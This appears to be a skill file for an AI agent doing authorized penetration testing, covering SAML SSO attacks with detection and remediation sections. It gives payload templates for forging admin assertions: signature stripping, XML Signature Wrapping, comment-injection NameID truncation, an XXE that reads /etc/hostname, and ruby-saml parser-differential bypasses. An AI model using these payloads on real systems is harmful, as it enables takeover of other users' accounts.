---
name: godmode-saml
description: "SAML SSO attacks for authorized testing: XML Signature Wrapping (XSW1-8), signature exclusion/stripping, XML comment and canonicalization injection to truncate NameID, parser-differential bypass (REXML vs Nokogiri, ruby-saml CVE-2024-45409 / CVE-2025-25291/25292 / CVE-2025-66567/66568), XXE in SAML messages, assertion/response replay, recipient/audience/InResponseTo confusion, and IdP/SP metadata spoofing. Covers decoding SAMLRequest/Response (deflate+base64), SAML Raider and manual assertion forging, and signature-validation triage. Load when testing SAML SSO, an ACS endpoint, SAMLResponse/SAMLRequest parameters, or IdP-initiated login."
version: "1.2.0"
last_verified: "2026-12-25"
category: auth
surface: "SAML 2.0 single sign-on (SP/IdP)"
severity: critical
difficulty: advanced
triggers:
  - "saml"
  - "saml sso"
  - "xml signature wrapping"
  - "xsw"
  - "samlresponse"
  - "saml raider"
  - "assertion consumer service"
  - "idp initiated login"
  - "ruby-saml"
  - "signature exclusion"
tags:
  - saml
  - sso
  - xml
  - authentication
  - auth
mitre:
  - T1606.002
  - T1550.001
cwe:
  - CWE-347
  - CWE-287
  - CWE-611
owasp:
  - "A07:2021"
  - "A07:2025"
  - "A02:2021"
  - "A04:2025"
capec:
  - CAPEC-473
tools:
  - saml-raider
  - burp-suite
  - xmlsec1
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-jwt
  - godmode-oauth
  - godmode-auth-bypass
  - godmode-session-attacks
authorization: required
sources:
  - title: "Somorovsky et al. — On Breaking SAML: Be Whoever You Want to Be (USENIX Security 2012)"
    url: "https://www.usenix.org/conference/usenixsecurity12/technical-sessions/presentation/somorovsky"
    date: "2012-08"
    kind: research
  - title: "GitHub Security Lab — Sign in as anyone: Bypassing SAML SSO with parser differentials"
    url: "https://github.blog/security/vulnerability-research/sign-in-as-anyone-bypassing-saml-sso-authentication-with-parser-differentials/"
    date: "2025-03"
    kind: research
  - title: "NVD — CVE-2024-45409 (ruby-saml signature verification bypass)"
    url: "https://nvd.nist.gov/vuln/detail/CVE-2024-45409"
    date: "2024-09"
    kind: cve
  - title: "SAML Raider — Burp extension (Compass Security)"
    url: "https://github.com/CompassSecurity/SAMLRaider"
    kind: tool
  - title: "HackTricks — SAML Attacks"
    url: "https://book.hacktricks.xyz/pentesting-web/saml-attacks"
    kind: research
  - title: "OWASP — SAML Security Cheat Sheet"
    url: "https://cheatsheetseries.owasp.org/cheatsheets/SAML_Security_Cheat_Sheet.html"
    kind: standard
  - title: "PortSwigger Research — SAML roulette: the hacker always wins (Gareth Heyes)"
    url: "https://portswigger.net/research/saml-roulette-the-hacker-always-wins"
    date: "2025-03-18"
    kind: research
  - title: "PortSwigger Research — The Fragile Lock: Novel Bypasses For SAML Authentication (Zakhar Fedotkin; BH EU 2025 slides)"
    url: "https://portswigger.net/research/the-fragile-lock"
    date: "2025-12-10"
    kind: research
  - title: "GitHub Advisory — ruby-saml CVE-2025-66568 void canonicalization (GHSA-x4h9-gwv3-r4m4)"
    url: "https://github.com/SAML-Toolkits/ruby-saml/security/advisories/GHSA-x4h9-gwv3-r4m4"
    date: "2025-12-09"
    kind: advisory
  - title: "GitHub Advisory — ruby-saml CVE-2025-66567 incomplete fix for CVE-2025-25292 (GHSA-9v8j-x534-2fx3)"
    url: "https://github.com/SAML-Toolkits/ruby-saml/security/advisories/GHSA-9v8j-x534-2fx3"
    date: "2025-12-09"
    kind: advisory
  - title: "GitHub Advisory — ruby-saml CVE-2025-54572 DoS (Base64 check before size limit) (GHSA-rrqh-93c8-j966)"
    url: "https://github.com/SAML-Toolkits/ruby-saml/security/advisories/GHSA-rrqh-93c8-j966"
    date: "2025-07-30"
    kind: advisory
  - title: "GitLab Advisory DB — ruby-saml CVE-2025-66567 / CVE-2025-66568"
    url: "https://advisories.gitlab.com/gem/ruby-saml/CVE-2025-66567/"
    date: "2025-12"
    kind: advisory
---

# SAML SSO Attacks — Offensive Testing Methodology

SAML lets an Identity Provider assert "this is user X" to a Service Provider via a signed XML document. Security rests entirely on the SP correctly validating that signature over the exact assertion it then trusts. XML's flexibility — multiple elements, comments, entities, and two different parsers disagreeing about the same document — makes "validate the signature over the right thing" surprisingly hard, and that gap is where SAML is broken. The prize is authenticating as any user, including admins.

> **Authorization:** Only test SAML flows for accounts and SPs/IdPs within a written, authorized scope. Forging an assertion to log in as another user is account takeover — demonstrate with test accounts you control and a minimal read. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Capture and decode** the `SAMLRequest`/`SAMLResponse`. Redirect binding = base64(DEFLATE(xml)); POST binding = base64(xml).
2. **Map what's signed** — the whole Response, just the Assertion, both, or neither — and identify the `NameID`, `Conditions` (`NotOnOrAfter`, `AudienceRestriction`), `SubjectConfirmationData` (`Recipient`, `InResponseTo`), and `Issuer`.
3. **Signature-exclusion probe** — strip the signature. Accepted = instant forge.
4. **XML Signature Wrapping (XSW)** — keep a valid signature over an original element but make the SP *process* your injected, unsigned one.
5. **Parser/canonicalization bugs** — comment injection to truncate NameID; REXML/Nokogiri differentials (ruby-saml CVEs); XXE in the XML.
6. **Forge the assertion** for your test identity, replay, prove impact, report the exact validation flaw.

---

## Reconnaissance & Surface Mapping

```bash
# Redirect binding (GET param): URL-decode -> base64 -decode -> raw inflate
python3 - <<'PY'
import base64, zlib, urllib.parse, sys
s = urllib.parse.unquote(sys.argv[1])
print(zlib.decompress(base64.b64decode(s), -15).decode())
PY "$SAMLResponse"

# POST binding: just base64 -decode
echo "$SAMLResponse" | base64 -d
```

In Burp, **SAML Raider** decodes/edits/re-encodes assertions inline and automates XSW and self-signed resigning. Note the SP's ACS (Assertion Consumer Service) URL and whether login is SP-initiated or IdP-initiated (IdP-initiated is more forgiving and often skips `InResponseTo`).

Identify the signature scope precisely:

```text
<Response>                      <- signed here?  (Reference URI points to Response ID)
  <Assertion>                   <- or signed here? (Reference URI points to Assertion ID)
    <Subject><NameID>user</NameID>...
    <Conditions NotOnOrAfter="..."><AudienceRestriction>...
    <AuthnStatement>...
  </Assertion>
</Response>
```

---

## Detection & Triage

```text
# TRIAGE 1 — signature exclusion / stripping
#   Remove the <Signature> element entirely (and/or the whole KeyInfo). Submit.
#   Accepted -> SP doesn't require a signature. Forge anything. CRITICAL.

# TRIAGE 2 — what is actually signed?
#   Change an UNSIGNED field (e.g. NameID when only Response is signed, or vice-versa).
#   If the change is honored AND login succeeds -> signature covers the wrong element.

# TRIAGE 3 — self-signed acceptance
#   Re-sign the whole message with your own cert (SAML Raider: "Send Certificate" / resign).
#   Accepted -> SP trusts any signer (no IdP cert pinning). Forge freely.

# TRIAGE 4 — wrapping susceptibility
#   Run XSW1..XSW8; a login as the injected NameID that the signature doesn't cover = XSW.

# TRIAGE 5 — library + version fingerprint
#   Identify the SAML library (ruby-saml, python3-saml, OneLogin, SimpleSAMLphp, OpenSAML, etc.)
#   and version from metadata/headers/behaviour. Map to the CVE table (parser-differential,
#   canonicalization, namespace confusion). A known-vulnerable version is often the fastest win.

# TRIAGE 6 — comment / canonicalization
#   Inject <!----> into NameID; test canonicalization failure (CVE-2025-66568 void C14N: a relative
#   namespace URI such as xmlns:ns="1" inside the signed node) that lets a wrapped node pass.
```

Decision tree (cheapest structural win first):

```text
Signature strippable (Triage 1)              -> unsigned forged assertion. CRITICAL. STOP.
else self-signed accepted (Triage 3)         -> re-sign with your cert, forge freely. STOP.
else library in a known-vuln range (Triage 5)-> use the matching CVE (parser differential / canonicalization).
else wrong element signed (Triage 2)         -> edit the unsigned element the app reads.
else XSW1..XSW8 (Triage 4)                   -> inject a forged node the resolver picks.
else comment/C14N (Triage 6)                 -> NameID truncation / wrapping past verification.
else replay / Audience-Recipient confusion   -> cross-SP or post-expiry reuse.
```

---

## Exploitation

### 1. Signature exclusion / stripping

If the SP only validates a signature when one is present, delete it and submit an unsigned, attacker-authored assertion with `NameID=admin`. Also try removing just `<ds:Signature>`, just `<KeyInfo>`, or emptying the `SignatureValue`.

### 2. XML Signature Wrapping (XSW1–XSW8)

The core idea (Somorovsky et al.): the signature is cryptographically valid over the *original* element, but you restructure the document so the SP's **signature-validation** logic checks the original element while its **business logic** reads a *different*, injected element you authored. The two look at different nodes because they resolve the assertion by different means (by ID, by position, "first match," etc.).

```text
# XSW pattern (schematic): keep the legitimately-signed Assertion, add a forged one.
<Response>
  <Assertion ID="forged">                 <- SP's app logic reads THIS (NameID=admin), unsigned
     <Subject><NameID>admin</NameID></Subject> ...
  </Assertion>
  <Assertion ID="original">               <- signature validates against THIS (NameID=you)
     <Signature>...Reference URI="#original"...</Signature>
     <Subject><NameID>you</NameID></Subject> ...
  </Assertion>
</Response>
```

The 8 canonical XSW variants differ in where the signed vs forged element sits (inside/outside the Response, inside `Object`, as sibling/child, with/without matching IDs). **SAML Raider's XSW automation** applies all variants quickly — iterate until one logs you in as the injected identity.

```text
# In SAML Raider: intercept the SAMLResponse -> "XSW" -> pick XSW1..XSW8 -> forward.
# Edit the NameID (and any role/group attributes) in the FORGED assertion, not the signed one.
```

### 3. XML comment injection (NameID truncation)

Some XML libraries, when extracting text, stop at or mishandle a comment node, so the SP reads a different `NameID` than the one covered/intended by the signature.

```text
<NameID>admin<!---->@attacker.com</NameID>
# A vulnerable text extractor may return "admin" (or "admin@attacker.com" partially),
# while the signature still validates over the whole node -> authenticate as "admin".
```

Also test `NameID` values like `admin<!---->extra` and leading/trailing comment placement.

### 4. Parser-differential bypass (ruby-saml class)

When signature verification and assertion extraction use **two different XML parsers** that disagree about the same bytes, you can craft a document where the verifier checks a benign signed node while the application consumes an attacker-controlled node.

```text
# ruby-saml used REXML (verify) and Nokogiri (read), which returned different nodes
# for the same XPath -> full SSO auth bypass. (GitHub Security Lab, 2025)
#   CVE-2024-45409  — Response signature not properly verified (fix 1.12.3 / 1.17.0)
#   CVE-2025-25291 / CVE-2025-25292 — REXML vs Nokogiri parser differential (fix 1.12.4 / 1.18.0)
#   CVE-2025-66567 — incomplete fix of 25292 (1.12.4 still bypassable; fix 1.18.0)
#   CVE-2025-66568 — void canonicalization: libxml2 C14N returns "" and the digest is taken over it (fix 1.18.0)
# Signature source for these: any XML the IdP already signs (metadata, ?sign=true metadata,
#   signed error responses, WS-Fed metadata), not only a captured login response ("The Fragile Lock").
# Test any SAML library for: does it verify and read with the same parser & the same node?
```

### 5. XXE in SAML messages

The SP parses attacker-influenced XML. If external entities aren't disabled, inject an XXE into the SAMLResponse for file read or SSRF (pivot to a dedicated XXE workflow):

```text
<?xml version="1.0"?>
<!DOCTYPE Response [<!ENTITY xxe SYSTEM "file:///etc/hostname">]>
<Response>...&xxe;...</Response>
# Blind XXE via external DTD + OAST if no direct reflection.
```

### 6. Assertion/response replay & confirmation confusion

```text
# Replay: resubmit a captured valid SAMLResponse. Accepted after first use / after NotOnOrAfter
#   -> missing one-time-use (InResponseTo/assertion ID tracking) or expiry enforcement.
# Recipient/Audience confusion: an assertion minted for SP-A (different Recipient/Audience)
#   accepted by SP-B -> missing AudienceRestriction / Recipient validation -> cross-SP ATO.
# InResponseTo: IdP-initiated acceptance of a Response with a forged/absent InResponseTo.
```

---

## Payload Arsenal

The curated techniques above cover the common path; the **full arsenal** — decode/encode recipes, every signature-exclusion variant, all XSW1–XSW8 placements with a copy-paste template, comment/canonicalization NameID-truncation payloads, parser-differential/namespace-confusion notes with the ruby-saml CVE map, XXE (incl. blind/OOB), replay/recipient confusion, self-signed cert steps, and attribute/authorization targets — is in [`arsenal.md`](arsenal.md).

```text
# Signature exclusion: delete <ds:Signature> | empty <SignatureValue> | break <Reference URI>
# XSW (edit NameID/role in the FORGED assertion only):
<Response><Assertion ID="_forged"><NameID>admin</NameID>...</Assertion>
         <Assertion ID="_orig"><Signature Reference="#_orig"/><NameID>you</NameID></Assertion></Response>
# Comment truncation:   <NameID>admin<!---->@attacker.com</NameID>
# XXE:  <!DOCTYPE Response [<!ENTITY xxe SYSTEM "file:///etc/hostname">]> ... &xxe;
# Attribute escalation:  <Attribute Name="role"><AttributeValue>admin</AttributeValue></Attribute>
```

## Bypass Playbook

SAML bypasses are structural (how the SP resolves/validates XML), not WAF-payload problems. High-signal moves (full set, each tied to the SP behaviour it defeats, in [`bypasses.md`](bypasses.md)):

- **"Is the right thing signed?" ladder:** strip signature; edit the unsigned element; XSW when the resolver picks by position/ID; self-sign when any signer is trusted; move to wrapping/parser-differential when the cert is pinned.
- **XSW placement sweep:** forged element before/after/inside the signed one; forged ID none/same/unique; Response- vs Assertion-level target; duplicate IDs.
- **Comment / canonicalization:** `<!---->` truncation (empty vs non-empty, leading/middle/trailing), null byte, inclusive vs exclusive C14N edge cases (CVE-2025-66568-class).
- **Parser differential / namespace confusion:** craft a doc the verifier and reader resolve to different nodes; XML round-trip; check library version against the CVE chain.
- **Replay / recipient / audience:** one-time-use gaps, post-expiry reuse, cross-SP reuse, absent InResponseTo on the IdP-initiated path.

---

## Current Techniques & Recent CVEs

Verify every CVE and version against the vendor advisory before reporting.

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2025-12 | **"The Fragile Lock"** (Zakhar Fedotkin, PortSwigger, 2025-12-10; BH EU 2025 slides) — attribute pollution (`ID` vs `samlp:ID` resolved differently by libxml2 and REXML), namespace confusion (REXML treats `xmlns`/`xml` as plain attributes), **void canonicalization** (a relative namespace URI such as `xmlns:ns="1"` makes libxml2 C14N fail, Nokogiri returns `""`, the digest is computed over the empty string -> "Golden SAML Response"), and reuse of any IdP-signed XML (signed metadata, signed error responses, WS-Fed metadata) as the signature source | ruby-saml < 1.18.0, php-saml, xmlseclibs < 3.1.4; XMLSec Library and Shibboleth xmlsectool not affected | PortSwigger Research; Burp extension d0ge/XSW |
| 2025-12 | **CVE-2025-66568 (ruby-saml)** — libxml2 canonicalization returns an empty string on invalid input and ruby-saml digests it as if C14N succeeded -> signature wrapping. CVSS 4.0 9.3 | ruby-saml < 1.18.0 (1.12.4 still affected); fixed **1.18.0** | GHSA-x4h9-gwv3-r4m4; cited by "The Fragile Lock" |
| 2025-12 | **CVE-2025-66567 (ruby-saml)** — incomplete fix for CVE-2025-25292: REXML vs Nokogiri differential still allows signature wrapping. CVSS 4.0 9.3 | ruby-saml < 1.18.0 (1.12.4 still affected); fixed **1.18.0** | GHSA-9v8j-x534-2fx3 |
| 2025-03 | **CVE-2025-25291 / CVE-2025-25292 (ruby-saml)** — REXML vs Nokogiri parser differential -> signature wrapping. CVSS 4.0 9.3 | ruby-saml < 1.12.4 and 1.13.0 to < 1.18.0; fixed 1.12.4 / 1.18.0 | GitHub Security Lab "Sign in as anyone" (GHSA-4vc4-m8qh-g8jm, GHSA-754f-8gm6-c4r2) |
| 2025-03 | **"SAML roulette"** (Gareth Heyes, PortSwigger, 2025-03-18) — XML round-trip (parse, serialize, re-parse mutations via comments/CDATA in a DOCTYPE SYSTEM id) plus namespace confusion through a duplicated DOCTYPE `!ATTLIST`; signature reused from public WS-Federation metadata. Same bug family as CVE-2025-25291/25292 (found independently by GitHub) | ruby-saml SPs; GitLab fixed in 17.9.2 / 17.8.5 / 17.7.7 | PortSwigger Research |
| 2024-09 | **CVE-2024-45409 (ruby-saml)** — signature of the Response not properly verified (XPath selector): anyone holding any IdP-signed document can forge assertions. CVSS 3.1 10.0 | ruby-saml < 1.12.3 and 1.13.0 to < 1.17.0; fixed 1.12.3 / 1.17.0 | NVD; GHSA-jw9c-mfg7-9rx2 |
| 2012 | **XML Signature Wrapping (XSW1–8)** — foundational, still effective where sig/app resolve different nodes | any SP with naive sig validation | Somorovsky et al., USENIX |
| ongoing | **XML comment NameID truncation** | SPs whose text extraction mishandles comment nodes | HackTricks / historical Duo/Uber-class bugs |
| ongoing | **Cross-SP assertion replay** (missing Audience/Recipient/one-time-use) | multi-SP IdPs | OWASP SAML Cheat Sheet |

Not a bypass: **CVE-2025-54572 (ruby-saml) is a denial of service** — the response is Base64-validated before `message_max_bytesize` is checked, so an oversized message exhausts resources (CVSS 4.0 6.9, affected <= 1.18.0, fixed 1.18.1, GHSA-rrqh-93c8-j966). Upgrade to 1.18.1+ to close it, but do not report it as an authentication bypass, and never send an oversized message to production to "prove" it.

The ruby-saml bypass chain (CVE-2024-45409 -> 25291/25292 -> 66567/66568) is the clearest modern lesson: **incremental fixes to signature validation keep failing**. Always check the exact library version against the vendor advisory, and re-test even "patched" SPs for the next wrapping/canonicalization variant.

---

## Proving Impact (Safe PoC)

- Forge/wrap an assertion for a **second test account you control** elevated to a higher role, log in, and perform one read-only privileged action. Screenshot the modified assertion (decoded), the request, and the authenticated response.
- For cross-SP replay, demonstrate between two SPs you're authorized to test.
- Do not forge a real user's `NameID` to "prove" takeover — use your own test identities and note the exact failed validation (e.g. "Response accepted with signature removed").

## Detection / Defender View

- **In logs (SP):** SAMLResponses with missing/empty `<Signature>` or `SignatureValue`; multiple `<Assertion>`/`<Response>` elements or duplicate IDs (wrapping); assertions signed by a non-pinned/unknown certificate; `NameID` values containing comment markup; the same assertion ID consumed more than once (replay); `Audience`/`Recipient` not matching this SP.
- **Signatures/queries:** alert on responses where the number of Assertion elements > 1 or where a Reference URI doesn't resolve to the element the app consumes; alert on self-signed/unexpected signer certs; detect `<!--` inside `NameID`; track assertion IDs for one-time use.
- **Hunt:** SSO logins as privileged users without a matching IdP authentication event; SP and IdP logs disagreeing on who logged in; library versions in the ruby-saml CVE ranges.

## Remediation

- **Require a signature** on the exact element you trust (prefer signing the Assertion; validate it, then read only from the validated Assertion). Reject unsigned responses.
- **Pin the IdP's signing certificate**; never accept self-signed or unexpected signers; validate the full certificate, not just presence of a signature.
- **Use one hardened parser** for both verification and data extraction; resolve the assertion by the same reference the signature covers; reject documents with multiple matching IDs or multiple assertions (this is the CVE-2024-45409 / parser-differential fix).
- **Disable DTDs/external entities** (XXE-safe parsing).
- **Enforce replay protection:** one-time-use assertion IDs, `NotOnOrAfter`, `InResponseTo` matching a request you issued, and strict `Recipient`/`AudienceRestriction` checks.
- Keep SAML libraries patched (ruby-saml >= 1.18.1 covers the bypasses above and the CVE-2025-54572 DoS; xmlseclibs >= 3.1.4); follow the OWASP SAML Cheat Sheet.
- Validate against a strict schema with few extension points, process only the elements the signature covers, and treat a failed or empty canonicalization as a hard error ("The Fragile Lock").

## Engagement Cheatsheet

```text
# 1. decode SAMLResponse (deflate+b64 for redirect; b64 for POST)
# 2. map signature scope: Response? Assertion? both? none?
# 3. strip signature -> accepted? (done)
# 4. resign with your cert (SAML Raider) -> accepted? (done)
# 5. XSW1..XSW8 via SAML Raider; edit NameID/role in the FORGED assertion
# 6. comment injection: <NameID>admin<!---->@x.com</NameID>
# 7. parser differential / library CVE check (ruby-saml etc.)
# 8. replay + Audience/Recipient confusion across SPs
# 9. prove with test identities, screenshot decoded assertion, report the exact flaw
```

## Pitfalls & OPSEC

- Redirect binding is DEFLATE (raw, windowBits=-15) then base64 then URL-encode — get the order right or you'll "corrupt" valid XML.
- Edit the **forged/injected** element for XSW, never the signed one — editing the signed element invalidates the signature and the test proves nothing.
- A signature that "validates" in your tool but is rejected by the SP means the SP pins a cert — move to wrapping, not resigning.
- Comment-injection behavior is library-specific; absence of the bug isn't proof the SP is safe against XSW.
- Forged logins create audit events; use test accounts and expect detection on well-instrumented SPs.

## Key References

- CWE-347 (improper signature verification), CWE-287, CWE-611 (XXE); OWASP A07:2021/A07:2025, A02:2021/A04:2025; CAPEC-473; ATT&CK T1606.002, T1550.001.
- Somorovsky et al., "On Breaking SAML" (USENIX Security 2012) — https://www.usenix.org/conference/usenixsecurity12/technical-sessions/presentation/somorovsky
- GitHub Security Lab — "Sign in as anyone" parser differentials (2025) — https://github.blog/security/vulnerability-research/sign-in-as-anyone-bypassing-saml-sso-authentication-with-parser-differentials/
- NVD — CVE-2024-45409 — https://nvd.nist.gov/vuln/detail/CVE-2024-45409
- SAML Raider (Compass Security) — https://github.com/CompassSecurity/SAMLRaider
- OWASP SAML Security Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/SAML_Security_Cheat_Sheet.html
- PortSwigger Research — SAML roulette: the hacker always wins — https://portswigger.net/research/saml-roulette-the-hacker-always-wins
- PortSwigger Research — The Fragile Lock (Fedotkin, 2025-12-10) — https://portswigger.net/research/the-fragile-lock
- PortSwigger Research — SAML roulette (Heyes, 2025-03-18) — https://portswigger.net/research/saml-roulette-the-hacker-always-wins
- ruby-saml advisories: GHSA-x4h9-gwv3-r4m4 (CVE-2025-66568), GHSA-9v8j-x534-2fx3 (CVE-2025-66567), GHSA-rrqh-93c8-j966 (CVE-2025-54572, DoS) — https://github.com/SAML-Toolkits/ruby-saml/security/advisories
- GitLab Advisory DB — ruby-saml CVE-2025-66567/66568 — https://advisories.gitlab.com/gem/ruby-saml/CVE-2025-66567/
- HackTricks — SAML Attacks — https://book.hacktricks.xyz/pentesting-web/saml-attacks
- Companion files: [`arsenal.md`](arsenal.md) (full attack set), [`bypasses.md`](bypasses.md) (signature-validation bypass playbook).
